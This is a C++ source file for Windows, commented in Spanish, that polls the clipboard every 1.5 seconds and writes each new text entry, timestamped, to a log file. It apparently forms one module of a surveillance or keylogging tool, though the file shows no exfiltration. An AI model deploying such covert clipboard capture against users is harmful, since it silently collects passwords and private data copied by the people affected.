#include "Clipboard.h"
#include "Utils.h"
#include <windows.h>
#include <string>

namespace Clipboard {
    void StartMonitoring() {
        std::string lastClipboard;
        while (true) {
            if (OpenClipboard(NULL)) {
                HANDLE hData = GetClipboardData(CF_UNICODETEXT);
                if (hData != NULL) {
                    wchar_t* pszText = static_cast<wchar_t*>(GlobalLock(hData));
                    if (pszText != NULL) {
                        std::wstring ws(pszText);
                        // Conversión simple a string (puedes mejorarla para UTF-8 si es necesario)
                        std::string currentClipboard(ws.begin(), ws.end());
                        
                        if (currentClipboard != lastClipboard && !currentClipboard.empty()) {
                            lastClipboard = currentClipboard;
                            Utils::WriteLog("\n[CLIPBOARD: " + Utils::GetDateTimeString() + "]\n" + currentClipboard + "\n");
                        }
                        GlobalUnlock(hData);
                    }
                }
                CloseClipboard();
            }
            Sleep(1500); // Polling cada 1.5 segundos para no saturar
        }
    }
}
